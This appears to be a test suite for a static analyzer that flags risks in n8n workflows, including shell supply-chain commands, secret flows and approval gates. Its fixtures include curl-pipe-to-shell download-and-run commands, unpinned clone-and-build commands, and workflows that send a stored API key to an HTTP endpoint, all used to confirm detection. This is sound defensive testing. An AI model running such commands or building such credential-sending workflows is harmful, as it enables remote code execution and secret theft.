import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdtempSync, writeFileSync, unlinkSync, rmdirSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import test from "node:test";
import { pythonExecutable } from "../test-support/python-executable.mjs";
import { createContext } from "../dist/workflow/static-context.js";
import { buildValueFlow } from "../dist/workflow/value-flow.js";
import {
  planSubworkflows,
  buildSubworkflowFlows,
} from "../dist/assessment/assessment-subworkflows.js";
import { analyzeExtendedSinks } from "../dist/rules/extended-sinks.js";
import { inspectShellSupplyChain } from "../dist/workflow/shell-supply-chain.js";
import { analyzeDefinitionRisks } from "../dist/rules/definition-risks.js";
import { analyzeExecutionEffects } from "../dist/rules/execution-effects.js";

const node = (name, type, parameters = {}, typeVersion = 1) => ({
  id: name,
  name,
  type: `n8n-nodes-base.${type}`,
  parameters,
  typeVersion,
});
const edge = (name) => ({ node: name, type: "main", index: 0 });
const chain = (...nodes) => ({
  nodes,
  connections: Object.fromEntries(
    nodes
      .slice(0, -1)
      .map((n, i) => [n.name, { main: [[edge(nodes[i + 1].name)]] }]),
  ),
});
const key = (ctx, name) => ctx.nodeByName.get(name).key;
const secret = (value) => value.sensitivityClasses.includes("secret_candidate");
const self = (name, value) =>
  node(
    name,
    "executeWorkflow",
    {
      workflowId: "={{ $workflow.id }}",
      workflowInputs: { mappingMode: "defineBelow", value },
    },
    1.4,
  );
const ordinary = (doc) =>
  node(
    "Child",
    "executeWorkflow",
    {
      source: "parameter",
      workflowJson: JSON.stringify(doc),
      workflowInputs: {
        mappingMode: "defineBelow",
        value: { payload: "public" },
      },
    },
    1.4,
  );
const plan = (doc) => {
  const result = planSubworkflows(Buffer.from(JSON.stringify(doc)));
  return {
    ...result,
    ...buildSubworkflowFlows(result.inputs, result.links, () => []),
  };
};

test("PR91 final review wrapped clone and build commands retain source candidates", () => {
  for (const command of [
    "env git clone https://example.test/a.git && cd a && npm install",
    "GIT_TERMINAL_PROMPT=0 git clone https://example.test/a.git && cd a && npm install",
    "git clone https://example.test/a.git && cd a && env npm install",
    "git clone https://example.test/a.git && cd a && NODE_ENV=production npm install",
    "git clone https://example.test/a.git && cd a && sudo npm install",
    "/usr/bin/git clone https://example.test/a.git && cd a && /usr/bin/make",
  ])
    assert.ok(
      inspectShellSupplyChain(command).risks.some(
        (r) => r.code === "command_unpinned_remote_source_build_candidate",
      ),
      command,
    );
  const pinned =
    "git clone https://example.test/a.git && cd a && git checkout " +
    "a".repeat(40) +
    " && ";
  for (const command of [
    "make -C ../other",
    "npm install unpinned-package",
    "pip install https://example.test/other.tar.gz",
  ])
    assert.ok(
      inspectShellSupplyChain(pinned + command).risks.some(
        (r) => r.code === "command_unpinned_remote_source_build_candidate",
      ),
      command,
    );
  assert.equal(
    inspectShellSupplyChain(pinned + "make install").risks.length,
    0,
  );
});

test("PR91 final review pipes execute downloaded bytes only for stdin interpreters", () => {
  for (const [interpreter, expected] of [
    ["sh", true],
    ["sh -s", true],
    ["sh -c 'echo safe'", false],
    ["sh -n", false],
    ["sh ./existing.sh", false],
    ["python -c 'print(1)'", false],
    ["python", true],
  ])
    assert.equal(
      inspectShellSupplyChain(
        `curl https://example.test/install.sh | ${interpreter}`,
      ).risks.some(
        (r) => r.code === "command_remote_script_execution_candidate",
      ),
      expected,
      interpreter,
    );
});

test("PR91 final review pinned approval and If nodes cannot establish an approval gate", () => {
  for (const pinned of [null, "Approval", "Gate"]) {
    const doc = chain(
      node("Approval", "emailSend", { operation: "sendAndWait" }, 2.1),
      node(
        "Gate",
        "if",
        {
          conditions: {
            combinator: "and",
            conditions: [
              {
                operator: {
                  type: "boolean",
                  operation: "true",
                  singleValue: true,
                },
                leftValue: "={{ $json.data.approved }}",
              },
            ],
          },
        },
        2.2,
      ),
      node(
        "Send",
        "emailSend",
        {
          operation: "send",
          toEmail: "dest@example.invalid",
          subject: "OK",
          text: "Approved",
        },
        2.1,
      ),
    );
    if (pinned)
      doc.pinData = { [pinned]: [{ json: { data: { approved: true } } }] };
    const ctx = createContext(Buffer.from(JSON.stringify(doc))),
      flow = buildValueFlow(ctx);
    assert.equal(
      analyzeExecutionEffects(ctx, flow)
        .flatMap((r) => r.findings)
        .some((f) =>
          f.evidence.some((e) => e.code === "approval_gate_branch_declared"),
        ),
      pinned === null,
      pinned,
    );
  }
});

test("PR91 final review self workflow tools preserve AI arguments and ignore hidden values", () => {
  for (const active of [true, false]) {
    const tool = {
      ...node("Tool", "executeWorkflow", {}, 2.2),
      type: "@n8n/n8n-nodes-langchain.toolWorkflow",
      parameters: {
        workflowId: { __rl: true, mode: "id", value: "={{ $workflow.id }}" },
        workflowInputs: {
          mappingMode: "defineBelow",
          schema: active
            ? [{ id: "url", displayName: "url", type: "string" }]
            : [],
          value: active
            ? { url: "={{ $fromAI('url','Target URL','string') }}" }
            : { url: "={{ $credentials.apiKey }}" },
        },
      },
    };
    const child = chain(
      node("Trigger", "executeWorkflowTrigger", { inputSource: "passthrough" }),
      node("Http", "httpRequest", { url: "={{ $json.url }}" }, 4.2),
    );
    child.nodes.push(tool);
    const run = plan(chain(node("Start", "manualTrigger"), ordinary(child))),
      input = run.inputs[1],
      flow = run.getFlow(input);
    const value = flow.output(key(input.context, "Trigger"), "url");
    assert.ok(
      value.origins.some((origin) => origin.kind === "model_generated"),
    );
    assert.equal(secret(value), false);
    if (active)
      assert.ok(
        analyzeDefinitionRisks(input.context, flow)
          .flatMap((r) => r.findings)
          .some(
            (f) =>
              f.severity === "high" &&
              f.evidence.some(
                (e) => e.code === "http_destination_external_input_candidate",
              ),
          ),
      );
  }
});

test("PR91 final review joins distinct hash return origins even when IDs match", () => {
  // JSON serialization conflates non-finite numeric constants with null.
  // Neither ordering may turn a possible return into a definite stopping guard.
  for (const [left, right] of [
    ["1e400", "null"],
    ["null", "1e400"],
  ]) {
    const jsCode = `function f(){if($json.flag)return ${left};else return ${right};}const value=f();if(value===null)throw new Error('stop');return [{json:{hash:$json.secret}}];`;
    const ctx = createContext(
      Buffer.from(
        JSON.stringify(
          chain(
            node("Read", "webhook"),
            node("Code", "code", { jsCode }, 2),
            node("Http", "httpRequest", { url: "https://example.test" }, 4.2),
          ),
        ),
      ),
    );
    const flow = buildValueFlow(ctx);
    assert.equal(flow.isBlockedByUpstreamGuard(key(ctx, "Http")), undefined);
    assert.equal(secret(flow.output(key(ctx, "Code"), "hash")), true);
  }
  for (const reversed of [false, true]) {
    const updated =
      "h.update($json.secret);return [{json:{hash:h.digest('hex')}}];";
    const unchanged = "return [{json:{hash:h.digest('hex')}}];";
    const code = `const h=require('crypto').createHash('sha256');if($json.flag){${reversed ? unchanged : updated}}else{${reversed ? updated : unchanged}}`;
    const doc = chain(
      node("Read", "webhook"),
      node("Code", "code", { jsCode: code }, 2),
      node(
        "Http",
        "httpRequest",
        {
          url: "https://example.test",
          sendBody: true,
          specifyBody: "json",
          jsonBody: "={{ $json.hash }}",
        },
        4.2,
      ),
    );
    const ctx = createContext(Buffer.from(JSON.stringify(doc))),
      flow = buildValueFlow(ctx);
    const value = flow.output(key(ctx, "Code"), "hash");
    assert.equal(secret(value), true);
    assert.ok(value.origins.some((o) => o.fieldPath === "/secret"));
    assert.ok(
      analyzeExtendedSinks(ctx, flow)
        .flatMap((r) => r.findings)
        .some((f) =>
          f.evidence.some((e) => e.code === "secret_candidate_transferred"),
        ),
    );
  }
});

test("PR91 final review imports invalidate only their own lexical SQL binding", () => {
  const prefix =
    "import sqlite3\ncur=sqlite3.connect(':memory:').cursor()\nsql='SELECT 1'\n";
  const sources = [
    prefix + "from queries import report_sql as sql\ncur.execute(sql)",
    prefix + "import queries as sql\ncur.execute(sql)",
    prefix + "import queries\ncur.execute(sql, (query,))",
    prefix +
      "def unused():\n import queries as sql\n return sql\ncur.execute(sql)",
    prefix + "from . import report_sql as sql\ncur.execute(sql)",
    prefix + "from .queries import report_sql as sql\ncur.execute(sql)",
    prefix + "from queries import *\ncur.execute(sql)",
    prefix + "from . import *\ncur.execute(sql)",
  ];
  const result = JSON.parse(
    execFileSync(
      pythonExecutable(),
      [
        fileURLToPath(
          new URL("../tools/native-inspection.py", import.meta.url),
        ),
        "python",
      ],
      {
        input: JSON.stringify({
          fields: sources.map((value, index) => ({
            index,
            value,
            inputProfile: "model_tool",
          })),
        }),
        encoding: "utf8",
        windowsHide: true,
      },
    ),
  );
  assert.equal(result.status, "completed");
  assert.equal(
    result.diagnostics.some((d) => d.code === "python_analysis_failed"),
    false,
  );
  const codes = (index) =>
    result.findings.filter((f) => f.fieldIndex === index).map((f) => f.code);
  for (const index of [0, 1, 4, 5, 6, 7])
    assert.ok(codes(index).includes("python_dynamic_sql_call"));
  for (const index of [2, 3])
    assert.deepEqual(codes(index), ["python_sql_execution_call"]);
});

test("PR91 final review explicit old Python reports its minimum requirement", () => {
  const python = pythonExecutable();
  const directory = mkdtempSync(join(tmpdir(), "pr91-python-version-"));
  const customize = join(directory, "sitecustomize.py");
  try {
    // Simulate the probe observing a pre-match-statement interpreter. Only
    // this child interpreter's version tuple changes; no analyzer is run.
    writeFileSync(
      customize,
      "import sys\nsys.version_info=(3,9,0,'final',0)\n",
    );
    const code = `import {pythonExecutable} from ${JSON.stringify(new URL("../test-support/python-executable.mjs", import.meta.url).href)};try{pythonExecutable();process.exitCode=1;}catch(error){if(!/Python 3\\.10/.test(error.message))throw error;console.log('minimum version rejected');}`;
    const result = execFileSync(
      process.execPath,
      ["--input-type=module", "-e", code],
      {
        env: {
          ...process.env,
          PYTHON: python,
          PYTHONPATH: directory,
          NODE_TEST_CONTEXT: undefined,
          PYTHONDONTWRITEBYTECODE: "1",
        },
        encoding: "utf8",
        windowsHide: true,
      },
    );
    assert.match(result, /minimum version rejected/);
  } finally {
    unlinkSync(customize);
    rmdirSync(directory);
  }
});

test("PR91 final review self inputs follow the same Trigger schema as ordinary calls", () => {
  for (const inputSource of ["workflowInputs", "passthrough"]) {
    const child = chain(
      node(
        "Trigger",
        "executeWorkflowTrigger",
        {
          inputSource,
          workflowInputs: {
            values: [
              { name: "payload", type: "any" },
              { name: "missing", type: "string" },
            ],
          },
        },
        1.1,
      ),
      self("Self", {
        payload: "={{ $credentials.apiKey }}",
        extra: "={{ $credentials.apiKey }}",
      }),
    );
    const run = plan(chain(node("Start", "manualTrigger"), ordinary(child))),
      input = run.inputs[1],
      flow = run.getFlow(input);
    assert.equal(
      secret(flow.output(key(input.context, "Trigger"), "payload")),
      true,
    );
    const extra = flow.output(key(input.context, "Trigger"), "extra");
    assert.equal(secret(extra), inputSource === "passthrough");
    if (inputSource === "workflowInputs") {
      assert.ok(extra.sensitivityBasis.includes("field_absent"));
      const missing = flow.output(key(input.context, "Trigger"), "missing");
      assert.equal(missing.presence, "present");
      assert.equal(secret(missing), false);
      assert.ok(missing.origins.every((origin) => origin.kind === "literal"));
    }
  }
});

test("PR91 final review self mappings have a bounded budget independent of sink branches", () => {
  const child = chain(
    node("Trigger", "executeWorkflowTrigger", { inputSource: "passthrough" }),
    node(
      "Http",
      "httpRequest",
      {
        url: "https://example.test",
        sendBody: true,
        specifyBody: "json",
        jsonBody: "={{ $credentials.apiKey }}",
      },
      4.2,
    ),
  );
  for (let i = 0; i < 18; i++)
    child.nodes.push(
      self(
        "Self" + i,
        Object.fromEntries(
          Array.from({ length: 128 }, (_, j) => [
            "f" + j,
            i === 0
              ? Array.from({ length: 40 }, (_, k) => j * 40 + k)
              : i * 128 + j,
          ]),
        ),
      ),
    );
  const run = plan(chain(node("Start", "manualTrigger"), ordinary(child))),
    input = run.inputs[1],
    flow = run.getFlow(input);
  flow.output(key(input.context, "Trigger"), "");
  assert.ok(
    run.links.some(
      (link) =>
        link.parentAnalysisKey === input.analysisKey &&
        link.codes.includes("subworkflow_argument_flow_budget_exceeded"),
    ),
  );
  assert.equal(
    secret(
      flow.resolveExpression(key(input.context, "Http"), "$credentials.apiKey"),
    ),
    true,
  );
  assert.ok(
    analyzeExtendedSinks(input.context, flow)
      .flatMap((r) => r.findings)
      .some((f) =>
        f.evidence.some((e) => e.code === "secret_candidate_transferred"),
      ),
  );
});
